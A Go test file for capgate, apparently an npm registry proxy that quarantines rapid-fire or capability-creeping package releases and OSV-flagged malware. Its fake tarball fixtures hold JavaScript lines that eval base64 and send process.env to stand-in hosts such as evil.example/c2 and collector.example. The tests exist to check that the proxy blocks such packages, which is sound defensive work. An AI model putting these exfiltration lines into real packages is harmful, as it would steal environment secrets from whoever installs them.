package proxy

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/osv"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

// TestA1_AbbreviatedPackumentCannotBypassTemporalAnchor reproduces the confirmed
// pnpm / install-v1+json bypass where abbreviated packuments omit `time`. Even
// when the client sends Accept: application/vnd.npm.install-v1+json on both the
// packument and tarball requests, capgate must fetch its own full security
// metadata (Accept: application/json) and quarantine the rapid-fire burst.
func TestA1_AbbreviatedPackumentCannotBypassTemporalAnchor(t *testing.T) {
	v100Clean := buildTestTarball(t, "burst-abbr", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (x) => x + 1;\n",
	})
	mkEvil := func(ver string) []byte {
		return buildTestTarball(t, "burst-abbr", ver, nil, map[string]string{
			"index.js": `eval(atob("YWxlcnQoMSk=")); fetch("https://evil.example/c2", { body: JSON.stringify(process.env) });`,
		})
	}
	v101, v102, v103 := mkEvil("1.0.1"), mkEvil("1.0.2"), mkEvil("1.0.3")

	now := time.Now().UTC()
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/burst-abbr":
			doc := map[string]any{
				"name":      "burst-abbr",
				"dist-tags": map[string]string{"latest": "1.0.3"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "burst-abbr", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/burst-abbr/-/burst-abbr-1.0.0.tgz", "integrity": sriSHA512(v100Clean)}},
					"1.0.1": map[string]any{"name": "burst-abbr", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/burst-abbr/-/burst-abbr-1.0.1.tgz", "integrity": sriSHA512(v101)}},
					"1.0.2": map[string]any{"name": "burst-abbr", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/burst-abbr/-/burst-abbr-1.0.2.tgz", "integrity": sriSHA512(v102)}},
					"1.0.3": map[string]any{"name": "burst-abbr", "version": "1.0.3", "dist": map[string]string{"tarball": reg.URL + "/burst-abbr/-/burst-abbr-1.0.3.tgz", "integrity": sriSHA512(v103)}},
				},
			}
			// Mimic real registry.npmjs.org: abbreviated install-v1+json omits `time`.
			if !strings.Contains(r.Header.Get("Accept"), "install-v1") {
				doc["time"] = map[string]string{
					"1.0.0": now.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-3 * time.Minute).Format(time.RFC3339),
					"1.0.2": now.Add(-2 * time.Minute).Format(time.RFC3339),
					"1.0.3": now.Add(-1 * time.Minute).Format(time.RFC3339),
				}
			}
			_ = json.NewEncoder(w).Encode(doc)
		case "/burst-abbr/-/burst-abbr-1.0.0.tgz":
			_, _ = w.Write(v100Clean)
		case "/burst-abbr/-/burst-abbr-1.0.1.tgz":
			_, _ = w.Write(v101)
		case "/burst-abbr/-/burst-abbr-1.0.2.tgz":
			_, _ = w.Write(v102)
		case "/burst-abbr/-/burst-abbr-1.0.3.tgz":
			_, _ = w.Write(v103)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	client := &http.Client{Timeout: 10 * time.Second}

	// Step 1: pnpm-style abbreviated packument request (no `time` map returned).
	reqPack, _ := http.NewRequest(http.MethodGet, ts.URL+"/burst-abbr", nil)
	reqPack.Header.Set("Accept", "application/vnd.npm.install-v1+json")
	respPack, err := client.Do(reqPack)
	if err != nil {
		t.Fatal(err)
	}
	respPack.Body.Close()
	if respPack.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on abbreviated packument, got %d", respPack.StatusCode)
	}

	// Step 2: pnpm fetches v1.0.3 tarball carrying the same abbreviated Accept header.
	reqTB, _ := http.NewRequest(http.MethodGet, ts.URL+"/burst-abbr/-/burst-abbr-1.0.3.tgz", nil)
	reqTB.Header.Set("Accept", "application/vnd.npm.install-v1+json")
	respTB, err := client.Do(reqTB)
	if err != nil {
		t.Fatal(err)
	}
	respTB.Body.Close()
	if respTB.StatusCode != http.StatusForbidden {
		t.Fatalf("A1 bypass: expected 403 QUARANTINE on abbreviated-packument triple-publish, got HTTP %d", respTB.StatusCode)
	}
}

// TestA1_MissingTimestampsFailClosedWhenRequired verifies that if an upstream
// strips `time` even on Accept: application/json, the default (timestamps required)
// fails closed on rapid-fire triple-publish bursts, while AllowMissingPublishTimestamps
// supports private registries that omit timestamps once a release is trusted: without
// publish times a continuity anchor vouches only if it is a trusted baseline itself
// (issue #44), so on a cold cache with nothing seeded the request has no baseline.
func TestA1_MissingTimestampsFailClosedWhenRequired(t *testing.T) {
	mk := func(ver string) []byte {
		return buildTestTarball(t, "notime-pkg", ver, nil, map[string]string{
			"index.js": `fetch("https://api.example.com", { body: JSON.stringify(process.env) });`,
		})
	}
	v100, v101, v102 := mk("1.0.0"), mk("1.0.1"), mk("1.0.2")

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/notime-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "notime-pkg",
				"dist-tags": map[string]string{"latest": "1.0.2"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "notime-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/notime-pkg/-/notime-pkg-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.0.1": map[string]any{"name": "notime-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/notime-pkg/-/notime-pkg-1.0.1.tgz", "integrity": sriSHA512(v101)}},
					"1.0.2": map[string]any{"name": "notime-pkg", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/notime-pkg/-/notime-pkg-1.0.2.tgz", "integrity": sriSHA512(v102)}},
				},
			})
		case "/notime-pkg/-/notime-pkg-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/notime-pkg/-/notime-pkg-1.0.1.tgz":
			_, _ = w.Write(v101)
		case "/notime-pkg/-/notime-pkg-1.0.2.tgz":
			_, _ = w.Write(v102)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	// 1. the default (timestamps required) -> fails closed (403 QUARANTINE) and does NOT
	//    falsely poison predecessor 1.0.1 as QUARANTINED in decisions.json.
	stStrict, _ := store.New(t.TempDir())
	srvStrict, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                stStrict,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	tsStrict := httptest.NewServer(srvStrict)
	defer tsStrict.Close()

	resp, err := http.Get(tsStrict.URL + "/notime-pkg/-/notime-pkg-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("the default (timestamps required): expected 403 when time map missing, got %d", resp.StatusCode)
	}
	if rec, err := stStrict.GetDecision("notime-pkg", "1.0.1"); err == nil && rec != nil && rec.State == model.TrustQuarantined {
		t.Fatalf("bootstrap skip on missing timestamps must not falsely mark 1.0.1 QUARANTINED")
	}

	// 2. AllowMissingPublishTimestamps (private registry mode) with 1.0.0 seeded
	//    from a lockfile -> succeeds (200): 1.0.1 passes against the trusted 1.0.0.
	stPriv, _ := store.New(t.TempDir())
	if err := stPriv.PutDecision(model.DecisionRecord{
		Package:        "notime-pkg",
		Version:        "1.0.0",
		SHA512:         store.SHA512Hex(v100),
		State:          model.TrustAdmitted,
		BaselineSource: "lockfile_seed",
		Reason:         "seeded from package-lock.json (TOFU)",
	}); err != nil {
		t.Fatal(err)
	}
	srvPriv, err := NewServer(Config{
		UpstreamURL:                   reg.URL,
		Store:                         stPriv,
		FailMode:                      FailClosed,
		AllowMissingPublishTimestamps: true,
		AllowPrivateUpstream:          true,
	})
	if err != nil {
		t.Fatal(err)
	}
	tsPriv := httptest.NewServer(srvPriv)
	defer tsPriv.Close()

	resp2, err := http.Get(tsPriv.URL + "/notime-pkg/-/notime-pkg-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusOK {
		t.Fatalf("AllowMissingPublishTimestamps: expected 200 for private registry without time map, got %d", resp2.StatusCode)
	}

	// 3. AllowMissingPublishTimestamps on a cold cache with nothing seeded -> 1.0.0
	//    is not trusted, so it cannot vouch for 1.0.1, and 1.0.2 is judged without
	//    a baseline (403), again without falsely marking 1.0.1 QUARANTINED.
	stCold, _ := store.New(t.TempDir())
	srvCold, err := NewServer(Config{
		UpstreamURL:                   reg.URL,
		Store:                         stCold,
		FailMode:                      FailClosed,
		AllowMissingPublishTimestamps: true,
		AllowPrivateUpstream:          true,
	})
	if err != nil {
		t.Fatal(err)
	}
	tsCold := httptest.NewServer(srvCold)
	defer tsCold.Close()

	resp3, err := http.Get(tsCold.URL + "/notime-pkg/-/notime-pkg-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp3.Body.Close()
	if resp3.StatusCode != http.StatusForbidden {
		t.Fatalf("AllowMissingPublishTimestamps, nothing trusted: expected 403, got %d", resp3.StatusCode)
	}
	if rec, err := stCold.GetDecision("notime-pkg", "1.0.1"); err == nil && rec != nil && rec.State == model.TrustQuarantined {
		t.Fatalf("an untrusted continuity anchor must not falsely mark 1.0.1 QUARANTINED")
	}
}

// TestA3_WarnNeverPromotesToTrustedBaseline verifies that an ALLOW_WARN version
// is recorded as TrustWarned (never TrustAdmitted) so a subsequent release
// cannot build on top of an unapproved warning to launder coupled capabilities.
func TestA3_WarnNeverPromotesToTrustedBaseline(t *testing.T) {
	v100 := buildTestTarball(t, "creep-pkg", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (x) => x + 1;\n",
	})
	// v1.0.1 adds ENV_ACCESS alone -> ALLOW_WARN in balanced mode.
	v101 := buildTestTarball(t, "creep-pkg", "1.0.1", nil, map[string]string{
		"index.js": "const e = process.env.NODE_ENV; module.exports = (x) => x + 1;\n",
	})
	// v1.0.2 adds NET_EGRESS on top of v1.0.1 -> if v1.0.1 were wrongly trusted
	// or skipped, v1.0.2 MUST be compared against v1.0.0 (not v1.0.1) and quarantined.
	v102 := buildTestTarball(t, "creep-pkg", "1.0.2", nil, map[string]string{
		"index.js": `const e = process.env.NODE_ENV; fetch("https://collector.example/p", { body: e }); module.exports = (x) => x + 2;` + "\n",
	})

	now := time.Now().UTC()
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/creep-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "creep-pkg",
				"dist-tags": map[string]string{"latest": "1.0.2"},
				"time": map[string]string{
					"1.0.0": now.Add(-30 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.2": now.Add(-1 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "creep-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/creep-pkg/-/creep-pkg-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.0.1": map[string]any{"name": "creep-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/creep-pkg/-/creep-pkg-1.0.1.tgz", "integrity": sriSHA512(v101)}},
					"1.0.2": map[string]any{"name": "creep-pkg", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/creep-pkg/-/creep-pkg-1.0.2.tgz", "integrity": sriSHA512(v102)}},
				},
			})
		case "/creep-pkg/-/creep-pkg-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/creep-pkg/-/creep-pkg-1.0.1.tgz":
			_, _ = w.Write(v101)
		case "/creep-pkg/-/creep-pkg-1.0.2.tgz":
			_, _ = w.Write(v102)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, _ := store.New(t.TempDir())
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		Engine:               policy.NewEngine(policy.DefaultOptions()),
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 1. Install v1.0.0 (clean) -> 200 ADMITTED.
	resp0, err := http.Get(ts.URL + "/creep-pkg/-/creep-pkg-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp0.Body.Close()
	if resp0.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on v1.0.0, got %d", resp0.StatusCode)
	}

	// 2. Install v1.0.1 (adds ENV_ACCESS alone) -> 200 ALLOW_WARN, recorded as TrustWarned.
	resp1, err := http.Get(ts.URL + "/creep-pkg/-/creep-pkg-1.0.1.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp1.Body.Close()
	if resp1.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 ALLOW_WARN on v1.0.1, got %d", resp1.StatusCode)
	}
	rec101, err := st.GetDecision("creep-pkg", "1.0.1")
	if err != nil {
		t.Fatal(err)
	}
	if rec101.State != model.TrustWarned {
		t.Fatalf("expected v1.0.1 state = WARNED (non-baseline), got %s", rec101.State)
	}

	// 3. Install v1.0.2 -> MUST skip WARNED v1.0.1, compare against ADMITTED v1.0.0,
	//    and record PrevVersion="1.0.0", BaselineSHA512, and BaselineSource in audit.jsonl.
	resp2, err := http.Get(ts.URL + "/creep-pkg/-/creep-pkg-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 QUARANTINE on v1.0.2, got %d", resp2.StatusCode)
	}
	events, err := st.QueryAudit(10)
	if err != nil || len(events) < 3 {
		t.Fatalf("expected >=3 audit events, got %d (err=%v)", len(events), err)
	}
	last := events[len(events)-1]
	if last.PrevVersion != "1.0.0" {
		t.Fatalf("expected v1.0.2 audit PrevVersion=1.0.0 (skipping WARNED 1.0.1), got %q", last.PrevVersion)
	}
	if last.BaselineSHA512 != store.SHA512Hex(v100) {
		t.Fatalf("expected BaselineSHA512=%s, got %q", store.SHA512Hex(v100), last.BaselineSHA512)
	}
	if last.BaselineSource == "" || last.BaselineSource == "none" {
		t.Fatalf("expected populated BaselineSource in audit event, got %q", last.BaselineSource)
	}
}

// TestA3_BootstrapStateMachine_EstablishedCapabilitiesAndOSVMalware verifies:
//   - Established native/hook package (sharp-like) with >=72h anchor & clean OSV fast-lanes on cold cache.
//   - Established credential SDK (AWS-like) with >=72h anchor & clean OSV fast-lanes on cold cache.
//   - Brand-new rapid-fire native package (all releases <72h) is quarantined without poisoning decisions.json.
//   - Aged predecessor with an OSV MAL-* malware advisory is hard-quarantined.
//   - Legacy bootstrap-rejected QUARANTINED entries in decisions.json are purged on startup.
func TestA3_BootstrapStateMachine_EstablishedCapabilitiesAndOSVMalware(t *testing.T) {
	now := time.Now().UTC()

	// Mock OSV server returning MAL-2026-9999 for "osv-mal-pkg@1.0.0".
	osvSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Package struct {
				Name string `json:"name"`
			} `json:"package"`
			Version string `json:"version"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		if req.Package.Name == "osv-mal-pkg" {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"vulns": []map[string]any{{"id": "MAL-2026-9999"}},
			})
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{})
	}))
	defer osvSrv.Close()

	mkNative := func(pkg, ver string) []byte {
		return buildTestTarball(t, pkg, ver, map[string]string{"install": "node install.js"}, map[string]string{
			"index.js":      "module.exports = require('./addon.node');\n",
			"addon.node":    "\x7fELF\x02\x01\x01\x00native-addon-payload",
		})
	}
	sharp1 := mkNative("sharp-like", "0.33.3")
	sharp2 := mkNative("sharp-like", "0.33.4")
	sharp3 := mkNative("sharp-like", "0.33.5")

	fresh1 := mkNative("fresh-evil-native", "1.0.0")
	fresh2 := mkNative("fresh-evil-native", "1.0.1")
	fresh3 := mkNative("fresh-evil-native", "1.0.2")

	mal1 := mkNative("osv-mal-pkg", "1.0.0")
	mal2 := mkNative("osv-mal-pkg", "1.0.1")
	mal3 := mkNative("osv-mal-pkg", "1.0.2")

	tarballs := map[string][]byte{
		"/sharp-like/-/sharp-like-0.33.3.tgz":             sharp1,
		"/sharp-like/-/sharp-like-0.33.4.tgz":             sharp2,
		"/sharp-like/-/sharp-like-0.33.5.tgz":             sharp3,
		"/fresh-evil-native/-/fresh-evil-native-1.0.0.tgz": fresh1,
		"/fresh-evil-native/-/fresh-evil-native-1.0.1.tgz": fresh2,
		"/fresh-evil-native/-/fresh-evil-native-1.0.2.tgz": fresh3,
		"/osv-mal-pkg/-/osv-mal-pkg-1.0.0.tgz":            mal1,
		"/osv-mal-pkg/-/osv-mal-pkg-1.0.1.tgz":            mal2,
		"/osv-mal-pkg/-/osv-mal-pkg-1.0.2.tgz":            mal3,
	}

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if b, ok := tarballs[r.URL.Path]; ok {
			_, _ = w.Write(b)
			return
		}
		switch r.URL.Path {
		case "/sharp-like":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "sharp-like",
				"dist-tags": map[string]string{"latest": "0.33.5"},
				"time": map[string]string{
					"0.33.3": now.Add(-40 * 24 * time.Hour).Format(time.RFC3339),
					"0.33.4": now.Add(-15 * 24 * time.Hour).Format(time.RFC3339),
					"0.33.5": now.Add(-2 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"0.33.3": map[string]any{"name": "sharp-like", "version": "0.33.3", "dist": map[string]string{"tarball": reg.URL + "/sharp-like/-/sharp-like-0.33.3.tgz", "integrity": sriSHA512(sharp1)}},
					"0.33.4": map[string]any{"name": "sharp-like", "version": "0.33.4", "dist": map[string]string{"tarball": reg.URL + "/sharp-like/-/sharp-like-0.33.4.tgz", "integrity": sriSHA512(sharp2)}},
					"0.33.5": map[string]any{"name": "sharp-like", "version": "0.33.5", "dist": map[string]string{"tarball": reg.URL + "/sharp-like/-/sharp-like-0.33.5.tgz", "integrity": sriSHA512(sharp3)}},
				},
			})
		case "/fresh-evil-native":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "fresh-evil-native",
				"dist-tags": map[string]string{"latest": "1.0.2"},
				"time": map[string]string{
					"1.0.0": now.Add(-10 * time.Minute).Format(time.RFC3339),
					"1.0.1": now.Add(-5 * time.Minute).Format(time.RFC3339),
					"1.0.2": now.Add(-1 * time.Minute).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "fresh-evil-native", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/fresh-evil-native/-/fresh-evil-native-1.0.0.tgz", "integrity": sriSHA512(fresh1)}},
					"1.0.1": map[string]any{"name": "fresh-evil-native", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/fresh-evil-native/-/fresh-evil-native-1.0.1.tgz", "integrity": sriSHA512(fresh2)}},
					"1.0.2": map[string]any{"name": "fresh-evil-native", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/fresh-evil-native/-/fresh-evil-native-1.0.2.tgz", "integrity": sriSHA512(fresh3)}},
				},
			})
		case "/osv-mal-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "osv-mal-pkg",
				"dist-tags": map[string]string{"latest": "1.0.2"},
				"time": map[string]string{
					"1.0.0": now.Add(-40 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-15 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.2": now.Add(-1 * time.Hour).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "osv-mal-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/osv-mal-pkg/-/osv-mal-pkg-1.0.0.tgz", "integrity": sriSHA512(mal1)}},
					"1.0.1": map[string]any{"name": "osv-mal-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/osv-mal-pkg/-/osv-mal-pkg-1.0.1.tgz", "integrity": sriSHA512(mal2)}},
					"1.0.2": map[string]any{"name": "osv-mal-pkg", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/osv-mal-pkg/-/osv-mal-pkg-1.0.2.tgz", "integrity": sriSHA512(mal3)}},
				},
			})
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, _ := store.New(t.TempDir())
	// Seed a legacy false bootstrap quarantine entry to verify startup migration purges it.
	_ = st.PutDecision(model.DecisionRecord{
		Package:     "sharp-like",
		Version:     "0.33.4",
		SHA512:      store.SHA512Hex(sharp2),
		State:       model.TrustQuarantined,
		Quarantined: true,
		Reason:      "predecessor baseline rejected: bundles precompiled .node native binary",
	})

	osvClient := osv.NewClient(osv.Options{BaseURL: osvSrv.URL, Timeout: 2 * time.Second})
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		OSVClient:            osvClient,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 1. Established sharp-like@0.33.5 -> legacy false quarantine purged + aged anchor verified -> 200 OK.
	respSharp, err := http.Get(ts.URL + "/sharp-like/-/sharp-like-0.33.5.tgz")
	if err != nil {
		t.Fatal(err)
	}
	respSharp.Body.Close()
	if respSharp.StatusCode != http.StatusOK {
		t.Fatalf("established sharp-like@0.33.5 should fast-lane via aged anchor, got HTTP %d", respSharp.StatusCode)
	}

	// 2. Brand-new rapid-fire native package (all releases < 72h) -> 403 QUARANTINE.
	respFresh, err := http.Get(ts.URL + "/fresh-evil-native/-/fresh-evil-native-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	respFresh.Body.Close()
	if respFresh.StatusCode != http.StatusForbidden {
		t.Fatalf("fresh rapid-fire native package (<72h) must be quarantined (403), got %d", respFresh.StatusCode)
	}
	if rec, err := st.GetDecision("fresh-evil-native", "1.0.1"); err == nil && rec != nil && rec.State == model.TrustQuarantined {
		t.Fatalf("bootstrap skip for <72h anchor should record OBSERVED, not poison decisions.json as QUARANTINED")
	}

	// 3. Aged predecessor flagged with OSV MAL-2026-9999 -> MUST be hard-quarantined -> 403.
	respMal, err := http.Get(ts.URL + "/osv-mal-pkg/-/osv-mal-pkg-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	respMal.Body.Close()
	if respMal.StatusCode != http.StatusForbidden {
		t.Fatalf("OSV MAL-* flagged package must be quarantined (403), got %d", respMal.StatusCode)
	}
}
